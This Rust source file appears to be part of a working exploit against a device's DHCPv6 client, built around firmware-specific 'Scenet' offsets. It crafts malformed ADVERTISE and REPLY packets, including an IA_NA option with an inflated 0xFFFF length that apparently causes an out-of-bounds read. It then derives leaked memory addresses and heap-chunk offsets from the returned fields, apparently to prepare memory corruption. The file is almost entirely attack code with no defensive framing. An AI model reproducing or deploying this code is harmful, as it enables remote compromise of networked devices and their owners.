use crate::firmware::ScenetOffsets;
use crate::protocol::*;

pub fn dhcp6_option(opt_type: u16, data: &[u8]) -> Vec<u8> {
    let mut buf = Vec::with_capacity(4 + data.len());
    buf.extend_from_slice(&opt_type.to_be_bytes());
    buf.extend_from_slice(&(data.len() as u16).to_be_bytes());
    buf.extend_from_slice(data);
    buf
}

pub fn dhcp6_msg(msg_type: u8, txid: &[u8], options: &[u8]) -> Vec<u8> {
    let mut buf = Vec::with_capacity(4 + options.len());
    buf.push(msg_type);
    buf.extend_from_slice(&txid[..3]);
    buf.extend_from_slice(options);
    buf
}

pub fn server_duid() -> Vec<u8> {
    vec![
        0x00, 0x01, 0x00, 0x01, // DUID-LL, HW=Ethernet
        0x18, 0x00, 0x05, 0x00, // time
        0xDE, 0xAD, 0xBE, 0xEF, 0xCA, 0xFE,
    ]
}

pub fn parse_dhcp6(data: &[u8]) -> Option<(u8, [u8; 3], Vec<(u16, Vec<u8>)>)> {
    if data.len() < 4 {
        return None;
    }
    let msg_type = data[0];
    let mut txid = [0u8; 3];
    txid.copy_from_slice(&data[1..4]);

    let mut opts = Vec::new();
    let mut pos = 4;
    while pos + 4 <= data.len() {
        let opt_type = u16::from_be_bytes([data[pos], data[pos + 1]]);
        let opt_len = u16::from_be_bytes([data[pos + 2], data[pos + 3]]) as usize;
        pos += 4;
        if pos + opt_len > data.len() {
            break;
        }
        opts.push((opt_type, data[pos..pos + opt_len].to_vec()));
        pos += opt_len;
    }

    Some((msg_type, txid, opts))
}

pub fn extract_iaid(ia_na_data: &[u8]) -> [u8; 4] {
    if ia_na_data.len() >= 4 {
        let mut iaid = [0u8; 4];
        iaid.copy_from_slice(&ia_na_data[..4]);
        iaid
    } else {
        [0, 0, 0, 1]
    }
}

pub fn craft_oob_advertise(txid: &[u8], cid: &[u8], iaid: &[u8; 4]) -> Vec<u8> {
    let cid_opt = dhcp6_option(OPT_CLIENTID, cid);
    let sid_opt = dhcp6_option(OPT_SERVERID, &server_duid());
    let non_pad = 4 + cid_opt.len() + sid_opt.len() + 4 + 4 + 8 + 4 + 4 + 8;
    let pad_data = 2044usize.saturating_sub(non_pad);

    let mut ia_data = iaid.to_vec();
    ia_data.extend_from_slice(&3600u32.to_be_bytes());
    ia_data.extend_from_slice(&5400u32.to_be_bytes());
    ia_data.extend_from_slice(&0xFFFFu16.to_be_bytes());
    ia_data.extend_from_slice(&(pad_data as u16).to_be_bytes());
    ia_data.extend(std::iter::repeat(0u8).take(pad_data));
    ia_data.extend_from_slice(&OPT_IA_ADDR.to_be_bytes());
    ia_data.extend_from_slice(&24u16.to_be_bytes());
    ia_data.extend_from_slice(&[0x20, 0x01, 0x0d, 0xb8, 0, 0, 0, 0]);
    ia_data.extend_from_slice(&[0; 8]);

    let mut opts = cid_opt;
    opts.extend(sid_opt);
    opts.extend(dhcp6_option(OPT_IA_NA, &ia_data));
    dhcp6_msg(DHCP6_ADVERTISE, txid, &opts)
}

pub fn craft_short_reply(txid: &[u8], cid: &[u8], iaid: &[u8; 4], lifetime: u32) -> Vec<u8> {
    let mut ia_data = iaid.to_vec();
    ia_data.extend_from_slice(&1u32.to_be_bytes());
    ia_data.extend_from_slice(&2u32.to_be_bytes());
    ia_data.extend_from_slice(&OPT_IA_ADDR.to_be_bytes());
    ia_data.extend_from_slice(&24u16.to_be_bytes());
    ia_data.extend_from_slice(&[0x20, 0x01, 0x0d, 0xb8]);
    ia_data.extend_from_slice(&[0; 12]);
    ia_data.extend_from_slice(&[0, 0, 0, 1]);
    ia_data.extend_from_slice(&lifetime.saturating_sub(1).max(1).to_be_bytes());
    ia_data.extend_from_slice(&lifetime.to_be_bytes());

    let mut opts = dhcp6_option(OPT_CLIENTID, cid);
    opts.extend(dhcp6_option(OPT_SERVERID, &server_duid()));
    opts.extend(dhcp6_option(OPT_IA_NA, &ia_data));
    opts.extend(dhcp6_option(OPT_STATUS, &0u16.to_be_bytes()));
    dhcp6_msg(DHCP6_REPLY, txid, &opts)
}

pub struct IaAddr {
    pub addr: [u8; 16],
    pub preferred: u32,
    pub valid: u32,
}

pub fn extract_ia_addr(ia_na_data: &[u8]) -> Option<IaAddr> {
    if ia_na_data.len() < 12 {
        return None;
    }
    let mut pos = 12;
    while pos + 4 <= ia_na_data.len() {
        let st = u16::from_be_bytes([ia_na_data[pos], ia_na_data[pos + 1]]);
        let sl = u16::from_be_bytes([ia_na_data[pos + 2], ia_na_data[pos + 3]]) as usize;
        if st == OPT_IA_ADDR && sl >= 24 && pos + 4 + sl <= ia_na_data.len() {
            let mut addr = [0u8; 16];
            addr.copy_from_slice(&ia_na_data[pos + 4..pos + 20]);
            let preferred = u32::from_be_bytes(
                ia_na_data[pos + 20..pos + 24].try_into().unwrap(),
            );
            let valid = u32::from_be_bytes(
                ia_na_data[pos + 24..pos + 28].try_into().unwrap(),
            );
            return Some(IaAddr {
                addr,
                preferred,
                valid,
            });
        }
        pos += 4 + sl;
    }
    None
}

pub fn derive_n(ia: &IaAddr, sn: &ScenetOffsets) -> Option<(u64, u64)> {
    let fd_lo = u32::from_le_bytes(ia.addr[12..16].try_into().unwrap()) as u64;
    let fd_hi = u32::from_le_bytes(ia.preferred.to_be_bytes()) as u64;
    let fd = (fd_hi << 32) | fd_lo;
    let bk_lo = u32::from_le_bytes(ia.valid.to_be_bytes()) as u64;
    let bk = (fd_hi << 32) | bk_lo;

    let (n_lo, n_hi) = sn.n_range;
    let align = sn.n_align;
    let ps = sn.pool_start;
    let pe = sn.pool_end;
    let std_hdr = sn.buf_hdr;

    let remainder = bk % align;
    let mut candidates: Vec<(bool, u64, u64, u64, u64)> = Vec::new();

    let mut buf_hdr = remainder;
    while buf_hdr < pe {
        if buf_hdr >= ps {
            let n = bk - buf_hdr;
            if n >= n_lo && n <= n_hi {
                let fd_off = fd.wrapping_sub(n);
                if fd_off >= ps && fd_off <= pe {
                    let before = buf_hdr < std_hdr;
                    let dist = if buf_hdr > std_hdr {
                        buf_hdr - std_hdr
                    } else {
                        std_hdr - buf_hdr
                    };
                    candidates.push((before, dist, n, fd_off, buf_hdr));
                }
            }
        }
        buf_hdr += align;
    }

    if candidates.is_empty() {
        return None;
    }

    candidates.sort();
    let (_, _, n, _, buf_hdr) = candidates[0];
    Some((n, buf_hdr))
}

pub fn std_options(cid: &[u8], iaid: &[u8; 4]) -> Vec<u8> {
    let opt_cid = dhcp6_option(OPT_CLIENTID, cid);
    let opt_sid = dhcp6_option(OPT_SERVERID, &server_duid());

    let mut ia_data = iaid.to_vec();
    ia_data.extend_from_slice(&3600u32.to_be_bytes());
    ia_data.extend_from_slice(&5400u32.to_be_bytes());
    ia_data.extend_from_slice(&OPT_IA_ADDR.to_be_bytes());
    ia_data.extend_from_slice(&24u16.to_be_bytes());
    ia_data.extend_from_slice(&[0xfe, 0x80, 0, 0]);
    ia_data.extend_from_slice(&[0; 12]);
    ia_data.extend_from_slice(&[0, 0, 0, 1]);
    ia_data.extend_from_slice(&300u32.to_be_bytes());
    ia_data.extend_from_slice(&600u32.to_be_bytes());

    let mut opts = opt_cid;
    opts.extend(opt_sid);
    opts.extend(dhcp6_option(OPT_IA_NA, &ia_data));
    opts.extend(dhcp6_option(OPT_STATUS, &0u16.to_be_bytes()));
    opts
}

pub fn alignment_pad(pos: usize) -> Vec<u8> {
    let pad_len = (8 - (pos % 8)) % 8;
    if pad_len == 0 {
        return Vec::new();
    }
    if pad_len >= 4 {
        dhcp6_option(0x7FFC, &vec![0u8; pad_len - 4])
    } else {
        dhcp6_option(0x7FFC, &vec![0u8; pad_len + 4])
    }
}

pub fn compute_chunk_off(cid: &[u8], iaid: &[u8; 4]) -> usize {
    let std = std_options(cid, iaid);
    let pos = 4 + std.len() + alignment_pad(4 + std.len()).len();
    pos + 4
}
